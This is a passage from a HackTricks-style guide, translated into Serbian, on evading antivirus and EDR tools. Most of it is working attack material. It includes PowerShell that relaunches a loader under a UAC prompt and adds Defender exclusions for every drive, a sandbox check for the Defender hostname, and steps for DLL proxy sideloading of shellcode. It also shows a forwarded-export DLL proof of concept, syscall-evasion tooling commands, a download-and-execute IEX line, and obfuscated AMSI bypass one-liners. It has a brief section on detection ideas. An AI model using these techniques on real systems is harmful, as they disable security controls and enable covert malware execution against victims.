# <span class="translation-source-anchor" id="zaobilaženje-antivirusa-av"></span><span class="translation-source-anchor" id="antivirus-av-bypass"></span>Zaobilaženje antivirusne zaštite (AV)

{{#include ../banners/hacktricks-training.md}}

**Ovu stranicu je prvobitno napisao** [**@m2rc_p**](https://twitter.com/m2rc_p)**!**

## <span class="translation-source-anchor" id="stop-defender"></span>Zaustavljanje Defendera

- [defendnot](https://github.com/es3n1n/defendnot): Alat za zaustavljanje rada Windows Defendera.
- [no-defender](https://github.com/es3n1n/no-defender): Alat za zaustavljanje rada Windows Defendera lažnim predstavljanjem drugog antivirusnog programa.
- [Onemogućite Defender ako imate administratorska prava](basic-powershell-for-pentesters/README.md)

### <span class="translation-source-anchor" id="uac-mamac-u-stilu-instalacionog-programa-pre-diranja-defendera"></span><span class="translation-source-anchor" id="installer-style-uac-bait-before-tampering-with-defender"></span>Namamljivanje UAC upitom u stilu instalacionog programa pre diranja Defendera

Javno dostupni učitavači koji se predstavljaju kao varalice za igre često se isporučuju kao nepotpisani instalacioni programi Node.js/Nexe, koji najpre **zatraže od korisnika povišena ovlašćenja** , a tek zatim onesposobe Defender. Postupak je jednostavan:

1. Proverite da li postoje administratorska ovlašćenja pomoću komande `net session`. Komanda uspeva samo kada pozivalac ima administratorska prava, pa neuspeh znači da se učitavač izvršava kao standardni korisnik.
2. Odmah ga ponovo pokrenite uz glagol `RunAs` da biste pokrenuli očekivani UAC upit za potvrdu, uz očuvanje originalne komandne linije.

```powershell
if (-not (net session 2>$null)) {
    powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -Verb RunAs -WindowStyle Hidden -ArgumentList '/c ""`<path_to_loader`>""'"
    exit
}
```

Žrtve već veruju da instaliraju „krekovan“ softver, pa obično prihvataju upit, čime zlonamerni softver dobija prava potrebna za izmenu Defenderovih smernica.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="široka-mppreference-izuzeća-za-svako-slovo-diska"></span><span class="translation-source-anchor" id="blanket-mppreference-exclusions-for-every-drive-letter"></span>Sveobuhvatna `MpPreference` izuzimanja za svako slovo diska

Kada dobije povišena ovlašćenja, lanci nalik GachiLoaderu maksimalno iskorišćavaju slepe tačke Defendera, umesto da potpuno zaustave uslugu. Učitavač najpre zaustavlja grafički nadzorni proces (`taskkill /F /IM SecHealthUI.exe`), a zatim dodaje **izuzetno široka izuzimanja** , tako da svaki korisnički profil, sistemski direktorijum i prenosivi disk postanu nedostupni za skeniranje:

```powershell
$targets = @('C:\Users\', 'C:\ProgramData\', 'C:\Windows\')
Get-PSDrive -PSProvider FileSystem | ForEach-Object { $targets += $_.Root }
$targets | Sort-Object -Unique | ForEach-Object { Add-MpPreference -ExclusionPath $_ }
Add-MpPreference -ExclusionExtension '.sys'
```

Ključna zapažanja:

- Petlja prolazi kroz svaki montirani sistem datoteka (D:\, E:\, USB memorije itd.), tako da se **svako buduće korisno opterećenje smešteno bilo gde na disku ignoriše**.
- Izuzimanje ekstenzije `.sys` predviđa buduće potrebe — napadači zadržavaju mogućnost da kasnije učitaju nepotpisane upravljačke programe, bez ponovnog diranja Defendera.
- Sve izmene se upisuju u `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions`, što kasnijim fazama omogućava da potvrde da su izuzimanja i dalje na snazi ili da ih prošire bez ponovnog pokretanja UAC upita.

Pošto nijedna Defenderova usluga nije zaustavljena, površne provere ispravnosti i dalje prijavljuju da je „antivirus aktivan“, iako provera u realnom vremenu uopšte ne obuhvata te putanje.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="av-evasion-metodologija"></span><span class="translation-source-anchor" id="av-evasion-methodology"></span>**Metodologija izbegavanja antivirusne zaštite**

Antivirusni programi trenutno koriste različite metode za proveru da li je datoteka zlonamerna: statičko otkrivanje, dinamičku analizu i, kod naprednijih EDR sistema, analizu ponašanja.

### <span class="translation-source-anchor" id="statička-detekcija"></span><span class="translation-source-anchor" id="static-detection"></span>**Statičko otkrivanje**

Statičko otkrivanje se postiže označavanjem poznatih zlonamernih nizova ili nizova bajtova u binarnim datotekama ili skriptama, kao i izdvajanjem informacija iz same datoteke (npr. opisa datoteke, naziva kompanije, digitalnih potpisa, ikone, kontrolne sume itd.). To znači da vas korišćenje poznatih javnih alata može lakše dovesti do otkrivanja, jer su oni verovatno već analizirani i označeni kao zlonamerni. Postoji nekoliko načina da se zaobiđe ova vrsta otkrivanja:

- **Шифровање**

Ако шифрујете бинарну датотеку, антивирус неће моћи да открије ваш програм, али ће вам бити потребан некакав учитавач који ће дешифровати програм и покренути га у меморији.

- **Замагљивање кода**

Понекад је довољно само променити неке ниске у бинарној датотеци или скрипти да би она прошла проверу антивируса, али то може одузети много времена, у зависности од тога шта покушавате да замаглите.

- **Прилагођени алати**

Ако развијете сопствене алате, неће постојати познати злонамерни потписи, али за то је потребно много времена и труда.

> [!TIP]
> Добар алат за проверу статичког откривања у програму Windows Defender је [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck). Он у основи дели датотеку на више сегмената, а затим тражи од програма Defender да скенира сваки појединачно. Тако вам може тачно показати које ниске или бајтови у бинарној датотеци су означени.

Топло препоручујем да погледате ову [YouTube плејлисту](https://www.youtube.com/playlist?list=PLj05gPj8rk_pkb12mDe4PgYZ5qPxhGKGf) о практичном избегавању антивирусне детекције.

### <span class="translation-source-anchor" id="offline-testovi-pe-karakteristika-za-statičke-klasifikatore"></span><span class="translation-source-anchor" id="offline-pe-feature-tests-for-static-classifiers"></span>Офлајн тестирање PE функција за статичке класификаторе

Бајтови упакованог или шифрованог корисног садржаја само су један од улаза у статички класификатор. EMBER2024 издваја PE функције, укључујући увозе, извозе, секције, заглавља и Authenticode податке.<sup>[[48]](#references)</sup> У једном експерименту са учитавачем, додавање 141 увоза који су деловали безазлено смањило је злонамерни резултат EMBER2024 за 93%, док су га увози повезани са малвером повећали. Ово је резултат за тај модел и те узорке, а не поуздан начин заобилажења одређеног AV/EDR производа.<sup>[[50]](#references)</sup>

При овлашћеном тестирању учитавача, задржите корисни садржај и путању извршавања непромењеним, мењајте само једну предвиђену променљиву у изградњи по варијанти и упоредите резултате офлајн. Прегледајте добијене PE функције, јер измена у изградњи може утицати на више група функција.<sup>[[49]](#references)[[50]](#references)</sup> Да бисте задржали предвиђене увозе у IAT-у, позивајте изабране Win32 API-је из достижног кода. Мењајте избор и распоредите места позива кроз различите изградње, уместо да правите фиксну функцију за камуфлажу која може постати потпис. У експерименту су такође пријављени нижи резултати уз важећи потпис кода, извозне уносе и већи број функција које увећавају `.pdata`; неважећи потпис је имао мали утицај, а утицај на `.pdata` био је незнатан.<sup>[[50]](#references)</sup>

Пакет `thrember` омогућава издвајање функција и обезбеђује моделе за тестирање. Након инсталације, употребите `thrember.download_models("models")` са постојећим директоријумом `models`, а затим покрените оцењивач из његовог надређеног директоријума: помоћна функција за преузимање мења тренутни радни директоријум. PE класификатор може да оцени директоријум са верзијама програма без слања датотека сервису за скенирање:<sup>[[48]](#references)</sup>

```python
from pathlib import Path
import lightgbm as lgb
import thrember

model = lgb.Booster(model_file="models/EMBER2024_PE.model")
for sample in sorted(Path("builds").glob("*.exe")):
    print(sample, thrember.predict_sample(model, sample.read_bytes()))
```

Током поређења користите непромењене верзије модела и екстрактора функција. Нижи офлајн резултат само показује како овај класификатор реагује на измењену бинарну датотеку; он не доказује избегавање анализе понашања, емулације, нити другачијег модела произвођача.<sup>[[49]](#references)[[50]](#references)</sup> За [полиморфизам по изградњи и камуфлирање спољне бинарне датотеке у виртуелизованим корисним садржајима](virtualized-payload-execution.md#camouflaging-the-outer-go-executable), погледајте засебни модел извршавања.

### <span class="translation-source-anchor" id="dinamička-analiza"></span><span class="translation-source-anchor" id="dynamic-analysis"></span>**Динамичка анализа**

Динамичка анализа је поступак у ком AV покреће вашу бинарну датотеку у изолованом окружењу и надгледа је ради откривања злонамерних активности (нпр. покушаја да дешифрује и прочита лозинке из прегледача, направи минидамп процеса LSASS итд.). Овај део може бити мало сложенији, али ево неколико ствари које можете да урадите како бисте заобишли изолована окружења.

- **Пауза пре извршавања** У зависности од начина имплементације, ово може бити одличан начин да се заобиђе динамичка анализа коју спроводи AV. AV има врло мало времена за скенирање датотека како не би ометао ток рада корисника, па дуге паузе могу да поремете анализу бинарних датотека. Проблем је у томе што многа AV изолована окружења могу једноставно да прескоче паузу, у зависности од начина на који су имплементирана.
- **Провера ресурса рачунара** Изолована окружења обично имају на располагању веома мало ресурса (нпр. < 2 GB RAM-а), јер би у супротном могла да успоре корисников рачунар. Овде можете бити и веома креативни, на пример, провером температуре процесора или чак брзине вентилатора — у изолованом окружењу можда неће бити имплементирано баш све.
- **Провере специфичне за рачунар** Ако желите да циљате корисника чија је радна станица придружена домену „contoso.local“, можете да проверите домен рачунара и утврдите да ли се поклапа са оним који сте навели. Ако се не поклапа, можете да подесите да се програм затвори.

Испоставља се да се рачунар у изолованом окружењу Microsoft Defender-а зове HAL9TH, па у злонамерном софтверу можете да проверите име рачунара пре покретања. Ако се име поклапа са HAL9TH, то значи да сте у Defender-овом изолованом окружењу, па можете да подесите да се програм затвори.

<figure><img src="../images/image (209).png" alt=""><figcaption><p>извор: <a href="https://youtu.be/StSLxFbVz0M?t=1439">https://youtu.be/StSLxFbVz0M?t=1439</a></p></figcaption></figure>

Још неколико заиста добрих савета од [@mgeeky](https://twitter.com/mariuszbit) за супротстављање изолованим окружењима

<figure><img src="../images/image (248).png" alt=""><figcaption><p><a href="https://discord.com/servers/red-team-vx-community-1012733841229746240">Red Team VX Discord</a> канал #malware-dev</p></figcaption></figure>

Као што смо већ рекли у овом посту, **јавни алати** ће пре или касније **бити откривени**, зато треба да се запитате:

На пример, ако желите да извучете дамп из LSASS-а, **да ли заиста морате да користите mimikatz**? Или бисте могли да употребите неки мање познат пројекат који такође прави дамп из LSASS-а?

Вероватно је исправан одговор ово друго. Узмимо mimikatz за пример: AV и EDR алати га вероватно означавају чешће него било који други злонамерни софтвер, ако не и најчешће. Иако је сам пројекат одличан, заобилажење AV алата помоћу њега може бити права ноћна мора, зато једноставно потражите алтернативе за оно што покушавате да постигнете.

> [!TIP]
> Када мењате корисне садржаје ради избегавања откривања, обавезно **искључите аутоматско слање узорака** у Defender-у и, молимо вас, озбиљно, **НЕ ОТПРЕМАЈТЕ НА VIRUSTOTAL** ако вам је циљ да дугорочно избегнете откривање. Ако желите да проверите да ли неки AV открива ваш корисни садржај, инсталирајте га на виртуелну машину, покушајте да искључите аутоматско слање узорака и тестирајте га тамо док не будете задовољни резултатом.

## <span class="translation-source-anchor" id="exes-vs-dlls"></span>EXE датотеке у односу на DLL датотеке

Кад год је то могуће, увек **дајте предност DLL датотекама ради избегавања откривања**. Према мом искуству, DLL датотеке се обично **много ређе откривају** и анализирају, па је ово врло једноставан трик за избегавање откривања у неким случајевима (наравно, ако ваш корисни садржај може да се покреће као DLL).

Као што видимо на овој слици, стопа откривања DLL корисног садржаја из Havoc-а на antiscan.me износи 4/26, док EXE корисни садржај има стопу откривања 7/26.

<figure><img src="../images/image (1130).png" alt=""><figcaption><p>Поређење обичног Havoc EXE корисног садржаја са обичним Havoc DLL корисним садржајем на antiscan.me</p></figcaption></figure>

Сада ћемо показати неколико трикова које можете да примените на DLL датотекама како бисте били много неприметнији.

## <span class="translation-source-anchor" id="dll-sideloading--proxying"></span>DLL бочно учитавање и проксирање

**DLL бочно учитавање** користи редослед претраге DLL датотека који примењује учитавач, тако што поставља рањиву апликацију и злонамерни садржај једне поред других.

Помоћу [Siofra](https://github.com/Cybereason/siofra) и следеће PowerShell скрипте можете да потражите програме подложне бочном учитавању DLL датотека:

```bash
Get-ChildItem -Path "C:\Program Files\" -Filter *.exe -Recurse -File -Name| ForEach-Object {
    $binarytoCheck = "C:\Program Files\" + $_
    C:\Users\user\Desktop\Siofra64.exe --mode file-scan --enum-dependency --dll-hijack -f $binarytoCheck
}
```

Ova komanda će prikazati listu programa podložnih DLL hijackingu u fascikli „C:\Program Files\\” i DLL datoteka koje pokušavaju da učitaju.

Toplo vam preporučujem da **sami istražite programe podložne DLL hijackingu/sideloadingu**; ova tehnika je prilično neprimetna kada se pravilno izvede, ali ako koristite javno poznate programe podložne DLL sideloadingu, lako možete biti otkriveni.

Samo postavljanje zlonamerne DLL datoteke sa imenom koje program očekuje da učita neće učitati vaš payload, jer program očekuje određene funkcije unutar te DLL datoteke. Da bismo rešili ovaj problem, koristićemo drugu tehniku pod nazivom **DLL proxying/forwarding**.

**DLL proxying** prosleđuje pozive koje program upućuje iz proxy (i zlonamerne) DLL datoteke ka originalnoj DLL datoteci, čime se čuva funkcionalnost programa i omogućava izvršavanje vašeg payload-a.

Koristiću projekat [SharpDLLProxy](https://github.com/Flangvik/SharpDllProxy) autora [@flangvik](https://twitter.com/Flangvik/).

Ovo su koraci koje sam pratio:

```
1. Find an application vulnerable to DLL Sideloading (siofra or using Process Hacker)
2. Generate some shellcode (I used Havoc C2)
3. (Optional) Encode your shellcode using Shikata Ga Nai (https://github.com/EgeBalci/sgn)
4. Use SharpDLLProxy to create the proxy dll (.\SharpDllProxy.exe --dll .\mimeTools.dll --payload .\demon.bin)
```

Poslednja komanda će nam dati 2 datoteke: šablon izvornog koda DLL-a i originalnu, preimenovanu DLL datoteku.

<figure><img src="../images/sharpdllproxy.gif" alt=""><figcaption></figcaption></figure>

```
5. Create a new visual studio project (C++ DLL), paste the code generated by SharpDLLProxy (Under output_dllname/dllname_pragma.c) and compile. Now you should have a proxy dll which will load the shellcode you've specified and also forward any calls to the original DLL.
```

Ovo su rezultati:

<figure><img src="../images/dll_sideloading_demo.gif" alt=""><figcaption></figcaption></figure>

I naš shellcode (kodiran pomoću [SGN](https://github.com/EgeBalci/sgn)) i proxy DLL imaju stopu detekcije 0/26 na sajtu [antiscan.me](https://antiscan.me)! Rekao bih da je to uspeh.

<figure><img src="../images/image (193).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Toplo vam **preporučujem** da pogledate [snimak S3cur3Th1sSh1t-ovog Twitch prenosa](https://www.twitch.tv/videos/1644171543) o DLL sideloadingu, kao i [ippsec-ov video](https://www.youtube.com/watch?v=3eROsG_WNpE), da biste detaljnije saznali više o onome o čemu smo razgovarali.

### <span class="translation-source-anchor" id="zloupotreba-prosleđenih-izvoza-forwardsideloading"></span><span class="translation-source-anchor" id="abusing-forwarded-exports-forwardsideloading"></span>Zloupotreba prosleđenih eksportovanih funkcija (ForwardSideLoading)

Windows PE moduli mogu da eksportuju funkcije koje su zapravo „prosleđivači”: umesto da ukazuje na kod, unos za eksport sadrži ASCII string oblika `TargetDll.TargetFunc`. Kada pozivalac razrešava eksport, Windows loader će:

- Učitati `TargetDll` ako već nije učitan
- Razrešiti `TargetFunc` iz njega

Važno ponašanje koje treba razumeti:
- Ako je `TargetDll` KnownDLL, preuzima se iz zaštićenog prostora imena KnownDLLs (npr. ntdll, kernelbase, ole32).<sup>[[15]](#references)</sup>
- Ako `TargetDll` nije KnownDLL, koristi se uobičajeni redosled pretrage DLL-ova, koji obuhvata i direktorijum modula koji vrši prosleđivanje.

Time se omogućava primitiv za indirektni sideloading: pronađite potpisanu DLL datoteku koja eksportuje funkciju prosleđenu modulu čije ime nije KnownDLL, a zatim smestite tu potpisanu DLL datoteku u isti direktorijum sa DLL datotekom pod kontrolom napadača, čije je ime potpuno isto kao ime prosleđenog ciljnog modula. Kada se pozove prosleđena eksportovana funkcija, loader razrešava prosleđivanje i učitava vašu DLL datoteku iz istog direktorijuma, čime izvršava vaš DllMain.<sup>[[13]](#references)</sup>

Primer zabeležen na Windowsu 11:

```
keyiso.dll KeyIsoSetAuditingInterface -> NCRYPTPROV.SetAuditingInterface
```

`NCRYPTPROV.dll` nije KnownDLL, pa se razrešava uobičajenim redosledom pretrage.

PoC (kopirajte i nalepite):
1) Kopirajte potpisanu sistemsku DLL datoteku u direktorijum u koji može da se upisuje.
```
copy C:\Windows\System32\keyiso.dll C:\test\
```
2) U isti direktorijum postavite zlonamernu datoteku `NCRYPTPROV.dll`. Minimalni DllMain je dovoljan za izvršavanje koda; ne morate da implementirate prosleđenu funkciju da biste pokrenuli DllMain.
```c
// x64: x86_64-w64-mingw32-gcc -shared -o NCRYPTPROV.dll ncryptprov.c
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved){
    if (reason == DLL_PROCESS_ATTACH){
        HANDLE h = CreateFileA("C\\\\test\\\\DLLMain_64_DLL_PROCESS_ATTACH.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if(h!=INVALID_HANDLE_VALUE){ const char *m = "hello"; DWORD w; WriteFile(h,m,5,&w,NULL); CloseHandle(h);}        
    }
    return TRUE;
}
```
3) Pokrenite prosleđivanje pomoću potpisanog LOLBin-a:
```
rundll32.exe C:\test\keyiso.dll, KeyIsoSetAuditingInterface
```

Uočeno ponašanje:
- rundll32 (potpisan) učitava bočni `keyiso.dll` (potpisan)
- Prilikom razrešavanja `KeyIsoSetAuditingInterface`, učitavač prati prosleđivanje do `NCRYPTPROV.SetAuditingInterface`
- Učitavač zatim učitava `NCRYPTPROV.dll` iz `C:\test` i izvršava njegov `DllMain`
- Ako `SetAuditingInterface` nije implementiran, dobićete grešku „nedostaje API“ tek nakon što se `DllMain` već pokrene

Saveti za lov:
- Usredsredite se na prosleđene izvoze kod kojih ciljni modul nije KnownDLL. KnownDLL-ovi su navedeni u okviru `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`.
- Prosleđene izvoze možete nabrojati pomoću alata kao što su:
```
dumpbin /exports C:\Windows\System32\keyiso.dll
# forwarders appear with a forwarder string e.g., NCRYPTPROV.SetAuditingInterface
```
- Pogledajte popis prosleđivača za Windows 11 da biste potražili kandidate: https://hexacorn.com/d/apis_fwd.txt<sup>[[14]](#references)</sup>

Ideje za detekciju/odbranu:
- Nadgledajte LOLBin-ove (npr. rundll32.exe) koji učitavaju potpisane DLL-ove sa putanja koje nisu sistemske, a zatim učitavaju ne-KnownDLL-ove istog osnovnog imena iz tog direktorijuma
- Upozoravajte na lance procesa/modula kao što je: `rundll32.exe` → `keyiso.dll` van sistemskih putanja → `NCRYPTPROV.dll` na putanjama koje korisnik može da upisuje
- Primenjujte smernice za integritet koda (WDAC/AppLocker) i zabranite upisivanje i izvršavanje u direktorijumima aplikacija

## <span class="translation-source-anchor" id="freeze"></span>[**Zamrzavanje**](https://github.com/optiv/Freeze)

`Freeze is a payload toolkit for bypassing EDRs using suspended processes, direct syscalls, and alternative execution methods`

Možete koristiti Freeze da biste neprimetno učitali i izvršili svoj shellcode.

```
Git clone the Freeze repo and build it (git clone https://github.com/optiv/Freeze.git && cd Freeze && go build Freeze.go)
1. Generate some shellcode, in this case I used Havoc C2.
2. ./Freeze -I demon.bin -encrypt -O demon.exe
3. Profit, no alerts from defender
```

<figure><img src="../images/freeze_demo_hacktricks.gif" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Izbegavanje detekcije je igra mačke i miša; ono što danas funkcioniše može biti otkriveno sutra, zato se nikada ne oslanjajte samo na jedan alat i, ako je moguće, pokušajte da povežete više tehnika izbegavanja.

## <span class="translation-source-anchor" id="directindirect-syscalls--ssn-resolution-syswhispers4"></span>Direktni/indirektni sistemski pozivi i razrešavanje SSN-a (SysWhispers4)

EDR sistemi često postavljaju **inline kuke u korisničkom režimu** na sistemske pozivne stubove u `ntdll.dll`. Da biste zaobišli te kuke, možete da generišete **direktne** ili **indirektne** sistemske pozivne stubove koji učitavaju ispravan **SSN** (broj sistemske usluge) i prelaze u režim jezgra bez izvršavanja zakačene ulazne tačke izvoza.<sup>[[32]](#references)</sup>

**Opcije pozivanja:**
- **Direktno (ugrađeno)**: emituje se instrukcija `syscall`/`sysenter`/`SVC #0` u generisanom stubu (ne pristupa se izvozu iz `ntdll`).
- **Indirektno**: skače se na postojeći gadget `syscall` unutar `ntdll`, tako da izgleda kao da prelaz u jezgro potiče iz `ntdll` (korisno za izbegavanje heuristike); **nasumično indirektno** bira gadget iz skupa za svaki poziv.
- **Lov na jaje**: izbegava se ugrađivanje statičkog niza opkoda `0F 05` na disk; niz sistemskog poziva razrešava se tokom izvršavanja.

**Стратегије за разрешавање SSN-ова отпорне на hook-ове:**
- **FreshyCalls (VA sort)**: закључивање SSN-ова сортирањем syscall stub-ова по виртуелној адреси, уместо читањем бајтова stub-а.
- **SyscallsFromDisk**: мапира чист `\KnownDlls\ntdll.dll`, чита SSN-ове из његовог `.text`, а затим га одмапира (заобилази све hook-ове у меморији).
- **RecycledGate**: комбинује закључивање SSN-ова сортирањем по VA са провером opcode-а када је stub чист; ако је под hook-ом, прелази на закључивање по VA.
- **HW Breakpoint**: поставља DR0 на инструкцију `syscall` и користи VEH за хватање SSN-а из `EAX` током извршавања, без анализирања бајтова под hook-ом.

Пример употребе SysWhispers4:
```bash
# Indirect syscalls + hook-resistant resolution
python syswhispers.py --preset injection --method indirect --resolve recycled

# Resolve SSNs from a clean on-disk ntdll
python syswhispers.py --preset injection --method indirect --resolve from_disk --unhook-ntdll

# Hardware breakpoint SSN extraction
python syswhispers.py --functions NtAllocateVirtualMemory,NtCreateThreadEx --resolve hw_breakpoint
```

При анализирању чистих x64 syscall извоза из `ntdll` ради добијања SSN-а, подржите и `4C 8B D1 B8` (`mov r10, rcx; mov eax, imm32`) и исти низ коме претходи `F3 0F 1E FA` (`endbr64`). Други случај је stub са CET префиксом: парсер који претпоставља да се SSN увек налази на истом померају неће га пронаћи. Ако иницијализација индиректног syscall-а не успе и учитавач пређе на `GetProcAddress`, позиви преко тих извоза могу поново наићи на hook-ове у корисничком режиму.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="alternativni-syscall-exporti-u-tprtdlldll"></span><span class="translation-source-anchor" id="alternate-syscall-exports-in-tprtdlldll"></span>Алтернативни syscall извози у `tprtdll.dll`

Пројекат наводи да је `tprtdll.dll` DLL потписан од Microsoft-а, присутан у `C:\Windows\System32\` у Windows-у 11, издање 26100 и новијим. Има засебне адресе кода у односу на `ntdll.dll`, па hook који мења само syscall улазну тачку у `ntdll` не мења и одговарајући stub у `tprtdll`. За разлику од горенаведених метода за разрешавање SSN-а, овај приступ учитава `tprtdll.dll` и директно позива доступан извоз `Nt*` или `Zw*` преко `GetProcAddress`. Проверите да ли DLL и потребни извози постоје и користите одговарајуће прототипове NT функција.<sup>[[55]](#references)</sup>

PoC за убацивање у сопствени процес користи `tprtdll!NtAllocateVirtualMemoryEx` за доделу RW меморије, копира бајтове помоћу `memcpy`, мења регион у RX помоћу `tprtdll!ZwProtectVirtualMemory`, и покреће нит помоћу `tprtdll!RtlCreateUserThread`.<sup>[[56]](#references)</sup> Варијанта за други процес захтева доступан handle циљног процеса и користи `WriteProcessMemory` за копирање.<sup>[[57]](#references)</sup> У инвентару извоза пројекта нема `NtOpenProcess`, `NtWriteVirtualMemory` ни `NtCreateThreadEx`, па не може свака операција убацивања да користи алтернативни извоз.<sup>[[55]](#references)</sup>

PoC не доказује да је `RtlCreateUserThread` директан syscall stub нити да његови интерни позиви заобилазе hook-ове у `ntdll` само зато што је извоз разрешен из `tprtdll`.<sup>[[56]](#references)</sup> Пример за други процес такође уграђује адресе функција `WinExec` и `ExitThread`, разрешене у процесу који врши убацивање; те адресе морају бити важеће у циљном процесу да би payload примера функционисао.<sup>[[57]](#references)</sup>

Ово заобилази само hook-ове ограничене на одговарајуће извозе из `ntdll`; не скрива syscall-ове од надзора на нивоу језгра.<sup>[[55]](#references)</sup> За путању убацивања која уместо тога избегава уписивање у удаљени процес и покретање нових нити, погледајте [Отимање нити преко назива нити и нити на чекању](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="amsi-anti-malware-scan-interface"></span>AMSI (интерфејс за скенирање против малвера)

AMSI је направљен да спречи „[малвер без датотеке](https://en.wikipedia.org/wiki/Fileless_malware)“. У почетку су антивирусни програми могли да скенирају само **датотеке на диску**, па, ако сте некако могли да извршите payload-е **директно у меморији**, антивирусни програм није могао ништа да учини да то спречи, јер није имао довољно увида.

Функција AMSI интегрисана је у следеће компоненте оперативног система Windows.

- Kontrola korisničkog naloga ili UAC (podizanje privilegija za instalaciju EXE, COM, MSI ili ActiveX datoteka)
- PowerShell (skripte, interaktivno korišćenje i dinamičko izvršavanje koda)
- Windows Script Host (wscript.exe i cscript.exe)
- JavaScript i VBScript
- Office VBA makroi

Omogućava antivirusnim rešenjima da pregledaju ponašanje skripti tako što izlaže sadržaj skripti u nešifrovanom i neobfuskiranom obliku.

Pokretanje `IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')` će prikazati sledeće upozorenje u Windows Defenderu.

<figure><img src="../images/image (1135).png" alt=""><figcaption></figcaption></figure>

Obratite pažnju na to kako dodaje `amsi:`, a zatim putanju do izvršne datoteke iz koje je skripta pokrenuta — u ovom slučaju, powershell.exe.

Nismo zapisali nijednu datoteku na disk, ali nas je AMSI ipak uhvatio u memoriji.

Štaviše, počevši od verzije **.NET 4.8**, C# kod se takođe obrađuje kroz AMSI. To utiče čak i na `Assembly.Load(byte[])` za učitavanje izvršavanja u memoriju. Zato se za izvršavanje u memoriji preporučuje korišćenje starijih verzija .NET-a (kao što je 4.7.2 ili starija) ako želite da izbegnete AMSI.

Postoji nekoliko načina da se zaobiđe AMSI:

- **Obfuskacija**

Pošto AMSI uglavnom radi na osnovu statičkih detekcija, izmena skripti koje pokušavate da učitate može biti dobar način da izbegnete detekciju.

Međutim, AMSI može da ukloni obfuskaciju sa skripti čak i kada imaju više slojeva, pa obfuskacija možda nije dobra opcija, u zavisnosti od toga kako je izvedena. Zbog toga zaobilaženje nije baš jednostavno. Ipak, ponekad je dovoljno da promenite nekoliko imena promenljivih i sve će biti u redu, tako da sve zavisi od toga koliko je nešto označeno kao sumnjivo.

- **Zaobilaženje AMSI-ja**

Pošto se AMSI implementira učitavanjem DLL-a u proces powershell (kao i cscript.exe, wscript.exe itd.), moguće je lako izvršiti neovlašćene izmene u njemu, čak i kada se pokreće kao korisnik bez privilegija. Zbog ovog nedostatka u implementaciji AMSI-ja, istraživači su pronašli više načina da izbegnu AMSI skeniranje.

**Izazivanje greške**

Ako se inicijalizacija AMSI-ja namerno prekine greškom (amsiInitFailed), skeniranje neće biti pokrenuto za trenutni proces. Ovo je prvobitno otkrio [Matt Graeber](https://twitter.com/mattifestation), a Microsoft je razvio potpis da spreči širu upotrebu.

```bash
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

Bila je dovoljna jedna linija PowerShell koda da AMSI učini neupotrebljivim za trenutni PowerShell proces. AMSI je, naravno, označio i ovu liniju, pa su potrebne određene izmene da bi se ova tehnika koristila.

Evo izmenjenog načina zaobilaženja AMSI-ja koji sam preuzeo iz ovog [Github Gist-a](https://gist.github.com/r00t-3xp10it/a0c6a368769eec3d3255d4814802b5db).

```bash
Try{#Ams1 bypass technic nº 2
      $Xdatabase = 'Utils';$Homedrive = 'si'
      $ComponentDeviceId = "N`onP" + "ubl`ic" -join ''
      $DiskMgr = 'Syst+@.MÂ£nÂ£g' + 'e@+nt.Auto@' + 'Â£tion.A' -join ''
      $fdx = '@ms' + 'Â£InÂ£' + 'tF@Â£' + 'l+d' -Join '';Start-Sleep -Milliseconds 300
      $CleanUp = $DiskMgr.Replace('@','m').Replace('Â£','a').Replace('+','e')
      $Rawdata = $fdx.Replace('@','a').Replace('Â£','i').Replace('+','e')
      $SDcleanup = [Ref].Assembly.GetType(('{0}m{1}{2}' -f $CleanUp,$Homedrive,$Xdatabase))
      $Spotfix = $SDcleanup.GetField($Rawdata,"$ComponentDeviceId,Static")
      $Spotfix.SetValue($null,$true)
   }Catch{Throw $_}
```

Imajte na umu da će ovo verovatno biti označeno čim ovaj članak bude objavljen, zato ne objavljujte nikakav kod ako planirate da ostanete neotkriveni.

**Izmena memorije**

Ovu tehniku je prvobitno otkrio [@RastaMouse](https://twitter.com/_RastaMouse/) i ona podrazumeva pronalaženje adrese funkcije "AmsiScanBuffer" u amsi.dll (odgovorne za skeniranje ulaza koje je dostavio korisnik) i njeno prepisivanje instrukcijama koje vraćaju kod E_INVALIDARG. Na taj način rezultat stvarnog skeniranja biće 0, što se tumači kao čist rezultat.

> [!TIP]
> Прочитајте [https://rastamouse.me/memory-patching-amsi-bypass/](https://rastamouse.me/memory-patching-amsi-bypass/) за детаљније објашњење.

Постоје и многе друге технике за заобилажење AMSI-ја у PowerShell-у. Погледајте [**ову страницу**](basic-powershell-for-pentesters/index.html#amsi-bypass) и [**овај репозиторијум**](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell) да бисте сазнали више.

### <span class="translation-source-anchor" id="preusmeravanje-amsi-com-pokazivača-za-skeniranje-umesto-patchovanja-amsiscanbuffer"></span><span class="translation-source-anchor" id="amsi-com-scan-pointer-redirection-instead-of-amsiscanbuffer-patching"></span>Преусмеравање показивача скенирања AMSI COM-а уместо закрпљивања функције `AmsiScanBuffer`

